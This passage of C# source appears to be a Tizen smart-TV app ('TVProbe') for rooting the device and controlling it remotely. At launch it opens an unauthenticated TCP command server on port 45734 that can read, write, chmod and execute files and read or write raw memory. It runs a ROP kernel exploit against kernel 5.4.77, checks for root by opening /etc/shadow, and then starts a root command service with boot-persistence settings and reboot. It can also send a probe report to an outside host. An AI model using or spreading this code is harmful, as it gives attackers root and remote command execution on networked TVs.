                if (buf[i] == (byte)'\n') { nl = i; break; }
            }
            if (nl >= 0) { ms.Write(buf, 0, nl); break; }
            ms.Write(buf, 0, n);
            if (ms.Length > MaxLine) break;
        }
        string line = Encoding.UTF8.GetString(ms.ToArray());
        int cr = line.IndexOf('\r');
        if (cr >= 0) line = line.Substring(0, cr);
        return line;
    }
    const string VconfBaselinePath = "/opt/usr/home/owner/apps_rw/org.tvroot1722.probe3/data/vconf-autostart-baseline.txt";
    const string VconfPriv = "http://tizen.org/privilege/internal/default/public";
    static readonly string[] VconfIntKeys = new string[] {
        "db/appfw/is_root_cold_boot",
        "db/menu/smart_hub/ontvsetting/auto_start",
        "db/menu/app_booting",
        "db/menu/system/smartfeatures/autorunsignage",
    };
    static readonly string[] VconfStrKeys = new string[] {
        "db/appfw/home_appid",
        "db/appfw/startup_appid",
        "db/appfw/booting_appid_backup",
        "db/appfw/current_fullscreen_appid_backup",
        "db/appfw/overlay_home_appid",
        "db/first_screen/type",
        "db/volt/last_service_app_booting",
        "db/menu/system/smartfeatures/autorun-defaultapp",
    };
    class VconfKeyRead {
        public bool Present;
        public string Type = "";
        public int IntValue;
        public string StrValue = "";
        public int Rc;
        public int Errno;
        public int ExtErrno;
    }
    class VconfBaselineEntry {
        public string Key = "";
        public string Type = "";
        public bool Present;
        public int IntValue;
        public string StrValue = "";
    }
    static string VconfKeyType(string key) {
        if (key == null) return null;
        foreach (string k in VconfIntKeys) if (k == key) return "int32";
        foreach (string k in VconfStrKeys) if (k == key) return "string";
        return null;
    }
    static string[] VconfAllKeys() {
        var all = new string[VconfIntKeys.Length + VconfStrKeys.Length];
        VconfIntKeys.CopyTo(all, 0);
        VconfStrKeys.CopyTo(all, VconfIntKeys.Length);
        return all;
    }
    static VconfKeyRead VconfReadKey(string key, string type) {
        var r = new VconfKeyRead();
        r.Type = type;
        r.StrValue = "";
        if (type == "int32") {
            int v = 0;
            int rc = vconf_get_int(key, out v);
            int err = rc == 0 ? 0 : Marshal.GetLastWin32Error();
            int ext = 0;
            try { ext = vconf_get_ext_errno(); } catch { }
            r.Rc = rc;
            r.Errno = err;
            r.ExtErrno = ext;
            if (rc == 0) { r.Present = true; r.IntValue = v; }
        } else {
            IntPtr p = vconf_get_str(key);
            int err = p == IntPtr.Zero ? Marshal.GetLastWin32Error() : 0;
            int ext = 0;
            try { ext = vconf_get_ext_errno(); } catch { }
            if (p == IntPtr.Zero) {
                r.Rc = -1;
                r.Errno = err;
                r.ExtErrno = ext;
                r.Present = false;
            } else {
                r.Rc = 0;
                r.Errno = 0;
                r.ExtErrno = ext;
                r.Present = true;
                try { r.StrValue = Marshal.PtrToStringAnsi(p) ?? ""; }
                finally { free(p); }
            }
        }
        return r;
    }
    static int VconfCreateViaBuxton(string key, string type, string strVal, int intVal, out string detail) {
        detail = "";
        IntPtr client = IntPtr.Zero;
        IntPtr layer = IntPtr.Zero;
        IntPtr val = IntPtr.Zero;
        try {
            int rcOpen = buxton_open(out client, IntPtr.Zero, IntPtr.Zero);
            if (rcOpen != 0) { detail = "buxton_open rc=" + rcOpen; return rcOpen; }
            layer = buxton_create_layer("system");
            if (layer == IntPtr.Zero) { detail = "buxton_create_layer NULL"; return -1; }
            val = type == "int32" ? buxton_value_create_int32(intVal) : buxton_value_create_string(strVal);
            if (val == IntPtr.Zero) { detail = "buxton_value_create NULL"; return -1; }
            int rc = buxton_create_value_sync(client, layer, key, VconfPriv, VconfPriv, val);
            if (rc != 0) {
                detail = "buxton_create_value_sync rc=" + rc + " errno=" + Marshal.GetLastWin32Error();
                return rc;
            }
            return 0;
        } finally {
            if (val != IntPtr.Zero) { try { buxton_value_free(val); } catch { } }
            if (layer != IntPtr.Zero) { try { buxton_free_layer(layer); } catch { } }
            if (client != IntPtr.Zero) { try { buxton_close(client); } catch { } }
        }
    }
    static string VconfSetOrCreateRaw(string key, string type, int intVal, string strVal) {
        var cur = VconfReadKey(key, type);
        if (cur.Present) {
            int rc = type == "int32" ? vconf_set_int(key, intVal) : vconf_set_str(key, strVal);
            if (rc != 0) {
                int err = Marshal.GetLastWin32Error();
                int ext = 0;
                try { ext = vconf_get_ext_errno(); } catch { }
                return "set failed rc=" + rc + " errno=" + err + " ext_errno=" + ext;
            }
        } else {
            string detail;
            int crc;
            try { crc = VconfCreateViaBuxton(key, type, strVal, intVal, out detail); }
            catch (Exception e) { return "create exception " + e.GetType().Name + ":" + e.Message; }
            if (crc != 0) return "create failed " + detail;
        }
        var rb = VconfReadKey(key, type);
        if (!rb.Present) return "verify failed: absent rc=" + rb.Rc + " errno=" + rb.Errno + " ext_errno=" + rb.ExtErrno;
        if (type == "int32") {
            if (rb.IntValue != intVal) return "verify mismatch expected=" + intVal + " actual=" + rb.IntValue;
        } else {
            if (!string.Equals(rb.StrValue, strVal, StringComparison.Ordinal)) {
                return "verify mismatch expected_b64=" + Convert.ToBase64String(Encoding.UTF8.GetBytes(strVal ?? ""))
                    + " actual_b64=" + Convert.ToBase64String(Encoding.UTF8.GetBytes(rb.StrValue ?? ""));
            }
        }
        return null;
    }
    static string VconfUnsetAndVerify(string key, string type) {
        int rc = vconf_unset(key);
        int err = rc == 0 ? 0 : Marshal.GetLastWin32Error();
        int ext = 0;
        try { ext = vconf_get_ext_errno(); } catch { }
        var rb = VconfReadKey(key, type);
        if (rb.Present) return "unset failed: still present rc=" + rc + " errno=" + err + " ext_errno=" + ext;
        return null;
    }
    static string VconfListCmd() {
        var sb = new StringBuilder();
        foreach (string key in VconfAllKeys()) {
            string type = VconfKeyType(key);
            var r = VconfReadKey(key, type);
            string val = type == "int32" ? r.IntValue.ToString(System.Globalization.CultureInfo.InvariantCulture) : (r.Present ? r.StrValue : "");
            sb.Append(key).Append('\t').Append(type)
                .Append("\tpresent=").Append(r.Present ? "1" : "0")
                .Append("\tvalue=").Append(val)
                .Append("\trc=").Append(r.Rc)
                .Append("\terrno=").Append(r.Errno)
                .Append("\text_errno=").Append(r.ExtErrno).Append('\n');
        }
        return sb.ToString();
    }
    static string VconfBaselineCmd(bool overwrite) {
        try {
            if (File.Exists(VconfBaselinePath) && !overwrite) {
                return "ERR baseline exists path=" + VconfBaselinePath + " (use overwrite)\n";
            }
            var sb = new StringBuilder();
            int keys = 0;
            foreach (string key in VconfAllKeys()) {
                string type = VconfKeyType(key);
                var r = VconfReadKey(key, type);
                string raw = "";
                if (r.Present) raw = type == "int32" ? r.IntValue.ToString(System.Globalization.CultureInfo.InvariantCulture) : (r.StrValue ?? "");
                string b64 = r.Present ? Convert.ToBase64String(Encoding.UTF8.GetBytes(raw)) : "";
                sb.Append(key).Append('\t').Append(type).Append('\t').Append(r.Present ? "1" : "0").Append('\t').Append(b64).Append('\n');
                keys++;
            }
            string dir = System.IO.Path.GetDirectoryName(VconfBaselinePath);
            if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
            string tmp = VconfBaselinePath + ".tmp";
            WriteAllTextFlush(tmp, sb.ToString());
            if (File.Exists(VconfBaselinePath)) File.Move(tmp, VconfBaselinePath, true);
            else File.Move(tmp, VconfBaselinePath);
            return "VCONFBASELINE OK path=" + VconfBaselinePath + " keys=" + keys + "\n";
        } catch (Exception e) {
            return "ERR vconfbaseline " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static bool VconfParseBaseline(string text, out System.Collections.Generic.Dictionary<string, VconfBaselineEntry> entries, out string err) {
        entries = new System.Collections.Generic.Dictionary<string, VconfBaselineEntry>(StringComparer.Ordinal);
        err = "";
        string norm = text.Replace("\r\n", "\n").Replace('\r', '\n');
        string[] lines = norm.Split('\n');
        for (int i = 0; i < lines.Length; i++) {
            string rawLine = lines[i];
            if (rawLine.Length == 0) continue;
            int lineNo = i + 1;
            string[] parts = rawLine.Split('\t');
            if (parts.Length != 4) { err = "line " + lineNo + " expected 4 tab fields"; return false; }
            string key = parts[0];
            string type = VconfKeyType(key);
            if (type == null) { err = "line " + lineNo + " unknown key " + key; return false; }
            if (!string.Equals(parts[1], type, StringComparison.Ordinal)) { err = "line " + lineNo + " type mismatch for " + key; return false; }
            if (entries.ContainsKey(key)) { err = "line " + lineNo + " duplicate key " + key; return false; }
            string p = parts[2];
            if (p != "0" && p != "1") { err = "line " + lineNo + " invalid present " + p; return false; }
            var e = new VconfBaselineEntry();
            e.Key = key;
            e.Type = type;
            e.Present = p == "1";
            string b64 = parts[3];
            if (!e.Present) {
                if (b64.Length != 0) { err = "line " + lineNo + " absent key has value"; return false; }
            } else {
                byte[] bytes;
                try { bytes = Convert.FromBase64String(b64); }
                catch { err = "line " + lineNo + " invalid base64"; return false; }
                string val = Encoding.UTF8.GetString(bytes);
                if (type == "int32") {
                    int iv;
                    if (!Int32.TryParse(val, System.Globalization.NumberStyles.Integer, System.Globalization.CultureInfo.InvariantCulture, out iv)) {
                        err = "line " + lineNo + " invalid int32 value";
                        return false;
                    }
                    e.IntValue = iv;
                } else {
                    e.StrValue = val;
                    e.IntValue = 0;
                }
            }
            entries[key] = e;
        }
        foreach (string key in VconfAllKeys()) {
            if (!entries.ContainsKey(key)) { err = "missing key " + key; return false; }
        }
        return true;
    }
    static string VconfRestoreCmd() {
        try {
            if (!File.Exists(VconfBaselinePath)) return "ERR baseline missing path=" + VconfBaselinePath + "\n";
            string text = File.ReadAllText(VconfBaselinePath);
            System.Collections.Generic.Dictionary<string, VconfBaselineEntry> entries;
            string perr;
            if (!VconfParseBaseline(text, out entries, out perr)) return "ERR baseline parse " + perr + "\n";
            var sb = new StringBuilder();
            int failures = 0;
            int keys = 0;
            foreach (string key in VconfAllKeys()) {
                keys++;
                var e = entries[key];
                string action = e.Present ? "set" : "unset";
                string why = null;
                try {
                    if (e.Present) why = VconfSetOrCreateRaw(key, e.Type, e.IntValue, e.StrValue);
                    else why = VconfUnsetAndVerify(key, e.Type);
                } catch (Exception ex) {
                    why = ex.GetType().Name + ":" + ex.Message;
                }
                if (why == null) sb.Append(key).Append(' ').Append(action).Append(" OK\n");
                else { failures++; sb.Append(key).Append(' ').Append(action).Append(" FAIL ").Append(why).Append('\n'); }
            }
            if (failures == 0) sb.Append("VCONFRESTORE OK keys=").Append(keys).Append('\n');
            else sb.Append("VCONFRESTORE FAIL keys=").Append(keys).Append(" failures=").Append(failures).Append('\n');
            return sb.ToString();
        } catch (Exception e) {
            return "ERR vconfrestore " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static string VconfSetCmd(string arg) {
        if (arg == null) arg = "";
        int sp = arg.IndexOf(' ');
        if (sp <= 0) return "ERR usage: vconfset <key> <value>\n";
        string key = arg.Substring(0, sp);
        string value = arg.Substring(sp + 1);
        string type = VconfKeyType(key);
        if (type == null) return "ERR key not whitelisted " + key + "\n";
        if (type == "int32") {
            int iv;
            if (!Int32.TryParse(value.Trim(), System.Globalization.NumberStyles.Integer, System.Globalization.CultureInfo.InvariantCulture, out iv)) {
                return "ERR int32 parse value=" + value + "\n";
            }
            try {
                string why = VconfSetOrCreateRaw(key, "int32", iv, "");
                if (why != null) return "ERR " + key + " " + why + "\n";
                return "VCONFSET OK key=" + key + " value=" + iv.ToString(System.Globalization.CultureInfo.InvariantCulture) + "\n";
            } catch (Exception e) {
                return "ERR " + e.GetType().Name + ":" + e.Message + "\n";
            }
        } else {
            try {
                string why = VconfSetOrCreateRaw(key, "string", 0, value);
                if (why != null) return "ERR " + key + " " + why + "\n";
                return "VCONFSET OK key=" + key + " value=" + value + "\n";
            } catch (Exception e) {
                return "ERR " + e.GetType().Name + ":" + e.Message + "\n";
            }
        }
    }
    static string RebootCmd() {
        try {
            int rc = reboot(unchecked((int)0x01234567));
            int err = Marshal.GetLastWin32Error();
            return "ERR reboot rc=" + rc + " errno=" + err + "\n";
        } catch (Exception e) {
            return "ERR reboot " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static string HandleRootCommand(string line, string token, string bootId) {
        try {
            line = (line ?? "").Trim();
            if (line.Length == 0) return "ERR empty\n";
            int sp = line.IndexOf(' ');
            string gotToken = sp < 0 ? line : line.Substring(0, sp);
            string cmd = sp < 0 ? "" : line.Substring(sp + 1).Trim();
            if (!string.Equals(gotToken, token, StringComparison.Ordinal)) return "ERR UNAUTHORIZED\n";
            if (cmd == "ping" || cmd == "status") return RootStatusLine(bootId);
            if (cmd == "rootproof") {
                if (!File.Exists(BootProofPath)) return "ERR proof missing\n";
                string p = File.ReadAllText(BootProofPath);
                if (!p.EndsWith("\n")) p += "\n";
                return p;
            }
            if (cmd.StartsWith("sysread ")) {
                var sp2 = cmd.Substring(8).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                if (sp2.Length < 1) return "ERR usage: sysread <path> <max>\n";
                return SysRead(sp2[0], sp2.Length > 1 ? Convert.ToInt32(sp2[1]) : 0);
            }
            if (cmd.StartsWith("writefile ")) {
                var wf = cmd.Substring(10).Trim().Split(new[] { ' ' }, 2, StringSplitOptions.RemoveEmptyEntries);
                if (wf.Length < 2) return "ERR usage: writefile <path> <b64>\n";
                return WriteFileCmd(wf);
            }
            if (cmd.StartsWith("chmod ")) {
                var cm = cmd.Substring(6).Trim().Split(new[] { ' ' }, 2, StringSplitOptions.RemoveEmptyEntries);
                if (cm.Length < 2) return "ERR usage: chmod <octal> <path>\n";
                return ChmodCmd(cm);
            }
            if (cmd == "vconflist") return VconfListCmd();
            if (cmd == "vconfbaseline") return VconfBaselineCmd(false);
            if (cmd.StartsWith("vconfbaseline ")) {
                string ba = cmd.Substring(14).Trim();
                if (ba == "overwrite") return VconfBaselineCmd(true);
                return "ERR usage: vconfbaseline [overwrite]\n";
            }
            if (cmd.StartsWith("vconfset ")) return VconfSetCmd(cmd.Substring(9));
            if (cmd == "vconfrestore") return VconfRestoreCmd();
            if (cmd.StartsWith("delpath ")) {
                string target = cmd.Substring(8).Trim();
                const string allowRoot = "/home/owner/share/tmp/sdk_tools/";
                if (!target.StartsWith(allowRoot, StringComparison.Ordinal) || target.IndexOf("..", StringComparison.Ordinal) >= 0) return "ERR path not allowed\n";
                try {
                    if (File.Exists(target)) { File.Delete(target); return "DELETED file " + target + "\n"; }
                    if (Directory.Exists(target)) { Directory.Delete(target, false); return "DELETED dir " + target + "\n"; }
                    return "MISSING " + target + "\n";
                } catch (Exception de) { return "ERR delpath " + de.GetType().Name + ":" + de.Message + "\n"; }
            }
            if (cmd == "sync") { sync(); return "SYNC_OK\n"; }
            if (cmd == "reboot") return RebootCmd();
            return "ERR unknown root command\n";
        } catch (Exception e) {
            return "ERR " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static void ServeRootLoop(TcpListener listener, string token, string bootId) {
        while (true) {
            TcpClient c = null;
            try {
                c = listener.AcceptTcpClient();
                c.ReceiveTimeout = 5000;
                c.SendTimeout = 5000;
                using (var s = c.GetStream()) {
                    string line = ReadRootLine(s);
                    string resp = HandleRootCommand(line, token, bootId);
                    var data = Encoding.UTF8.GetBytes(resp);
                    s.Write(data, 0, data.Length);
                    s.Flush();
                }
            } catch (Exception) {
                Thread.Sleep(50);
            } finally {
                if (c != null) { try { c.Close(); } catch { } }
            }
        }
    }
    static void BootBootstrap(bool manual) {
        if (!manual) {
            if (Interlocked.CompareExchange(ref bootAttemptActive, 1, 0) != 0) return;
        }
        bool rootActive = false;
        try {
            string bootId = ReadBootId();
            RootExploitRop.SetDataDir(BootDataDir);
            string ver = ReadFileSafe("/proc/version");
            uint appUid = getuid();
            BootLog("BOOTSTRAP start manual=" + manual + " boot_id=" + bootId + " uid=" + appUid + " euid=" + geteuid() + " uptime=" + ReadFileSafe("/proc/uptime"));
            if (ver.IndexOf("5.4.77", StringComparison.Ordinal) < 0) {
                WriteGuard("unsupported", bootId);
                BootLog("BOOTSTRAP unsupported kernel version=" + (ver.Length > 200 ? ver.Substring(0, 200) : ver));
                return;
            }
            string gs, gb;
            ReadGuard(out gs, out gb);
            if (gs == "halted" || gs == "unsupported") {
                BootLog("BOOTSTRAP skip guard state=" + gs + " guard_boot_id=" + gb);
                return;
            }
            if (gs == "pending") {
                if (gb != bootId) {
                    WriteGuard("halted", bootId);
                    BootLog("BOOTSTRAP boot-loop guard: pending previous_boot_id=" + gb + " current_boot_id=" + bootId + " -> halted");
                } else {
                    BootLog("BOOTSTRAP skip same-boot pending guard boot_id=" + bootId);
                }
                return;
            }
            if (gs != "" && gs != "success") {
                BootLog("BOOTSTRAP skip unknown guard state=" + gs);
                return;
            }
            WriteGuard("pending", bootId);
            BootLog("BOOTSTRAP guard pending boot_id=" + bootId);
            if (!manual) {
                for (int w = 0; w < 120; w++) {
                    string up = ReadFileSafe("/proc/uptime");
                    double sec = 0;
                    try {
                        int sp = up.IndexOf(' ');
                        sec = double.Parse(sp > 0 ? up.Substring(0, sp) : up, System.Globalization.CultureInfo.InvariantCulture);
                    } catch { sec = 0; }
                    if (sec >= 25.0) break;
                    Thread.Sleep(500);
                }
                Thread.Sleep(1000);
            }
            uint uid = 0;
            uint euid = 0;
            int maxAttempts = manual ? 1 : 3;
            for (int attempt = 1; attempt <= maxAttempts; attempt++) {
                BootLog("BOOTSTRAP calling RootExploitRopCmd telemetry=false attempt=" + attempt + " uptime=" + ReadFileSafe("/proc/uptime"));
                string res = RootExploitRop.RootExploitRopCmd("boot", false);
                uid = getuid();
                euid = geteuid();
                string resLog = res ?? "";
                if (resLog.Length > 1500) resLog = resLog.Substring(0, 1500);
                BootLog("BOOTSTRAP exploit returned attempt=" + attempt + " uid=" + uid + " euid=" + euid + " res=" + resLog.Replace("\n", " | "));
                if (uid == 0 && euid == 0) break;
                if (attempt < maxAttempts) Thread.Sleep(2000);
            }
            if (uid == 0 && euid == 0) {
                WriteGuard("success", bootId);
                string st = ReadFileSafe("/proc/thread-self/status");
                if (st.StartsWith("MISSING") || st.StartsWith("ERR:")) st = ReadFileSafe("/proc/self/status");
                var pst = new StringBuilder();
                foreach (string ln in st.Split('\n')) {
                    if (ln.StartsWith("Name:") || ln.StartsWith("Uid:") || ln.StartsWith("Gid:") || ln.StartsWith("CapPrm:") || ln.StartsWith("CapEff:") || ln.StartsWith("CapBnd:") || ln.StartsWith("NoNewPrivs:")) pst.Append(ln.Trim()).Append("\n");
                }
                int sf = open("/etc/shadow", 0);
                string sh = (sf >= 0) ? "OPEN_OK" : ("OPEN_FAIL errno=" + Marshal.GetLastWin32Error());
                if (sf >= 0) close(sf);
                string proof = "utc=" + DateTime.UtcNow.ToString("o") + "\n"
                    + "uid=" + uid + " euid=" + euid + "\n"
                    + "boot_id=" + bootId + "\n"
                    + "shadow=" + sh + "\n"
                    + "thread_status:\n" + pst.ToString();
                WriteAllTextFlush(BootProofPath, proof);
                string token = "";
                try {
                    if (File.Exists(BootTokenPath)) {
                        string existing = File.ReadAllText(BootTokenPath).Trim();
                        if (existing.Length >= 16) token = existing;
                    }
                } catch { }
                if (string.IsNullOrEmpty(token)) {
                    token = Guid.NewGuid().ToString("N");
                    File.WriteAllText(BootTokenPath, token);
                    BootLog("BOOTSTRAP token generated len=" + token.Length);
                } else {
                    BootLog("BOOTSTRAP token reused len=" + token.Length);
                }
                try {
                    int crc = chown(BootTokenPath, appUid, uint.MaxValue);
                    if (crc == 0) {
                        chmod(BootTokenPath, 384);
                    } else {
                        int cerr = Marshal.GetLastWin32Error();
                        BootLog("BOOTSTRAP token chown failed errno=" + cerr + " fallback chmod 0644");
                        chmod(BootTokenPath, 420);
                    }
                } catch (Exception ce) {
                    BootLog("BOOTSTRAP token chown/chmod error " + ce.GetType().Name + ":" + ce.Message);
                    try { chmod(BootTokenPath, 420); } catch { }
                }
                BootLog("BOOTSTRAP root verified proof written shadow=" + sh);
                var listener = new TcpListener(IPAddress.Any, RootServicePort);
                listener.Start();
                rootActive = true;
                BootLog("ROOT_SERVICE_STARTED port=" + RootServicePort + " uid=" + getuid() + " euid=" + geteuid());
                ServeRootLoop(listener, token, bootId);
                BootLog("ROOT_SERVICE_EXITED port=" + RootServicePort);
                try { listener.Stop(); } catch { }
            } else {
                WriteGuard("halted", bootId);
                BootLog("BOOTSTRAP root verification failed -> halted uid=" + uid + " euid=" + euid);
            }
        } catch (Exception e) {
            try {
                string bid = ReadBootId();
                WriteGuard("halted", bid);
                BootLog("BOOTSTRAP exception -> halted " + e.GetType().Name + ":" + e.Message + "\n" + e.StackTrace);
            } catch { }
        } finally {
            if (!rootActive) Interlocked.Exchange(ref bootAttemptActive, 0);
        }
    }
    static string HandleCommand(string line) {
        try {
            line = (line ?? "").Trim();
            if (line == "ping") return "PONG\n";
            if (line == "bootstatus") return BootStatusCmd();
            if (line == "bootreset") return BootResetCmd();
            if (line == "boottrigger") return BootTriggerCmd();
            if (line.StartsWith("exploitrop")) return RootExploitRop.RootExploitRopCmd(line.Length > 10 ? line.Substring(10).Trim() : "");
            if (line == "probe") return BuildReport();
            if (line == "uid") return "uid=" + ReadFileSafe("/proc/self/status") + "\n" + StatusLines();
            if (line.StartsWith("fdet ")) {
                var parts = line.Substring(5).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return RunFdet(parts);
            }
            if (line.StartsWith("read ")) {
                string path = line.Substring(5).Trim();
                var bytes = File.ReadAllBytes(path);
                return "OK " + Convert.ToBase64String(bytes) + "\n";
            }
            if (line.StartsWith("list ")) {
                string path = line.Substring(5).Trim();
                var sb = new StringBuilder();
                foreach (var d in Directory.GetDirectories(path)) sb.Append("D ").Append(d).Append("\n");
                foreach (var f in Directory.GetFiles(path)) {
                    long len = 0; try { len = new FileInfo(f).Length; } catch { }
                    sb.Append("F ").Append(len).Append(" ").Append(f).Append("\n");
                }
                return sb.ToString();
            }
            if (line.StartsWith("stat ")) {
                string path = line.Substring(5).Trim();
                var sb = new StringBuilder();
                sb.Append(File.Exists(path) ? "exists file" : (Directory.Exists(path) ? "exists dir" : "missing")).Append("\n");
                try { var fi = new FileInfo(path); if (fi.Exists) sb.Append("size=").Append(fi.Length).Append(" mtime=").Append(fi.LastWriteTimeUtc.ToString("o")).Append("\n"); } catch (Exception e) { sb.Append("stat err=").Append(e.Message).Append("\n"); }
                return sb.ToString();
            }
            if (line.StartsWith("rawmmap ")) {
                var p = line.Substring(8).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                string path = p[0];
                ulong addr = Convert.ToUInt64(p[1].StartsWith("0x") ? p[1].Substring(2) : p[1], 16);
                ulong len = Convert.ToUInt64(p[2].StartsWith("0x") ? p[2].Substring(2) : p[2], 16);
                int prot = p.Length > 3 ? Convert.ToInt32(p[3]) : 1;
                int flags = p.Length > 4 ? Convert.ToInt32(p[4]) : 1;
                int fd = open(path, 2);
                if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
                try {
                    uint pgoff = (uint)(addr >> 12);
                    IntPtr map = SyscallMmap2(192, IntPtr.Zero, new UIntPtr(len), prot, flags, fd, pgoff);
                    if (map == new IntPtr(-1)) return "mmap fail errno=" + Marshal.GetLastWin32Error() + " fd=" + fd + " pgoff=0x" + pgoff.ToString("x") + "\n";
                    var sb = new StringBuilder();
                    sb.Append("mmap ok ptr=0x").Append(map.ToInt64().ToString("x")).Append("\n");
                    try {
                        for (int i = 0; i < 4; i++) sb.Append("w").Append(i).Append("=").Append(Marshal.ReadInt32(map, i * 4).ToString("x8")).Append(" ");
                        sb.Append("\n");
                    } catch (Exception e) { sb.Append("read err=").Append(e.Message).Append("\n"); }
                    munmap(map, new UIntPtr(len));
                    return sb.ToString();
                } finally { close(fd); }
            }
            if (line.StartsWith("openflush ")) {
                string path = line.Substring(10).Trim();
                int fd = open(path, 2);
                if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
                close(fd); return "open ok\n";
            }
            if (line == "maps") return File.ReadAllText("/proc/self/maps");
            if (line == "iomem") return File.ReadAllText("/proc/iomem");
            if (line == "modules") return File.ReadAllText("/proc/modules");
            if (line.StartsWith("sysread ")) {
                var sp = line.Substring(8).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return SysRead(sp[0], sp.Length > 1 ? Convert.ToInt32(sp[1]) : 0);
            }
            if (line.StartsWith("statx ")) return StatxCmd(line.Substring(6).Trim());
            if (line.StartsWith("mmap2only ")) {
                var mp = line.Substring(10).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return Mmap2OnlyCmd(mp);
            }
            if (line.StartsWith("pread ")) {
                var pp = line.Substring(6).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return PreadCmd(pp);
            }
            if (line.StartsWith("teec3 ")) return TeecSwu3(line.Substring(6).Trim());
            if (line.StartsWith("memwrite ")) {
                var mw = line.Substring(9).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return MemWriteCmd(mw);
            }
            if (line.StartsWith("memread ")) {
                var mr = line.Substring(8).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return MemReadCmd(mr);
            }
            if (line.StartsWith("writefile ")) {
                var wf = line.Substring(10).Trim().Split(new[] { ' ' }, 2, StringSplitOptions.RemoveEmptyEntries);
                return WriteFileCmd(wf);
            }
            if (line.StartsWith("chmod ")) {
                var cm = line.Substring(6).Trim().Split(new[] { ' ' }, 2, StringSplitOptions.RemoveEmptyEntries);
                return ChmodCmd(cm);
            }
            if (line.StartsWith("execfile ")) {
                var ef = line.Substring(9).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return ExecFileCmd(ef);
            }
            if (line.StartsWith("socite_ex ")) {
                var sx = line.Substring(10).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return SociteExCmd(sx);
            }
            if (line.StartsWith("ioctl ")) {
                var ip = line.Substring(6).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return IoctlCmd(ip);
            }
            if (line.StartsWith("dmesg")) {
                var dp = line.Substring(5).Trim().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
                return DmesgCmd(dp);
            }
            return "ERR unknown command\n";
        } catch (Exception e) {
            return "ERR " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static void HandleClient(object state) {
        var c = (TcpClient)state;
        try {
            c.ReceiveTimeout = 5000;
            c.SendTimeout = 5000;
            using (var s = c.GetStream()) {
                var buf = new byte[4096];
                int n = s.Read(buf, 0, buf.Length);
                string line = n > 0 ? Encoding.UTF8.GetString(buf, 0, n) : "";
                int nl = line.IndexOf('\n'); if (nl >= 0) line = line.Substring(0, nl);
                string resp = HandleCommand(line);
                var data = Encoding.UTF8.GetBytes(resp);
                s.Write(data, 0, data.Length);
                s.Flush();
            }
        } catch (Exception) {
        } finally {
            try { c.Close(); } catch {}
        }
    }
    static void Serve(object state) {
        var listener = (TcpListener)state;
        while (true) {
            try {
                var c = listener.AcceptTcpClient();
                var t = new Thread(HandleClient);
                t.IsBackground = true;
                t.Start(c);
            } catch (Exception) {
                Thread.Sleep(100);
            }
        }
    }
    protected override void OnCreate() {
        base.OnCreate();
        string report = BuildReport();
        string server = "";
        try {
            var listener = new TcpListener(IPAddress.Any, 45734);
            listener.Start();
            var t = new Thread(Serve);
            t.IsBackground = true;
            t.Start(listener);
            server = "bound 45734";
        } catch (Exception e) { server = "BIND_FAIL:" + e.GetType().Name + ":" + e.Message; }
        report = report + "cmd_server=" + server + "\n";
        string reportHost = Environment.GetEnvironmentVariable("QN90B_REPORT_HOST") ?? "";
        if (reportHost.Length > 0) SendTo(reportHost, 45731, report);
        try {
            var w = Window.Instance;
            w.BackgroundColor = new Color(0f, 0f, 0f, 1f);
            w.Show();
            var title = new TextLabel {
                Text = "TVProbe 0.2.10 " + server,
                PointSize = 32,
                TextColor = new Color(0.4f, 0.8f, 1f, 1f),
                Position2D = new Position2D(80, 60),
                Size2D = new Size2D(1760, 60),
            };
            w.Add(title);
            var body = new TextLabel {
                Text = report,
                PointSize = 14,
                TextColor = new Color(1f, 1f, 1f, 1f),
                Position2D = new Position2D(80, 130),
                Size2D = new Size2D(1760, 880),
                MultiLine = true,
            };
            w.Add(body);
        } catch (Exception e) {
            try { File.WriteAllText("/home/owner/apps_rw/org.tvroot1722.probe/data/ui_error.txt", e.ToString()); } catch { }
        }
        try {
            var bootThread = new Thread(() => BootBootstrap(false));
            bootThread.IsBackground = true;
            bootThread.Start();
        } catch (Exception e) { BootLog("BOOTSTRAP spawn failed " + e.GetType().Name + ":" + e.Message); }
    }
    public static void Main(string[] args) {
        new ProbeApp().Run(args);
    }
}


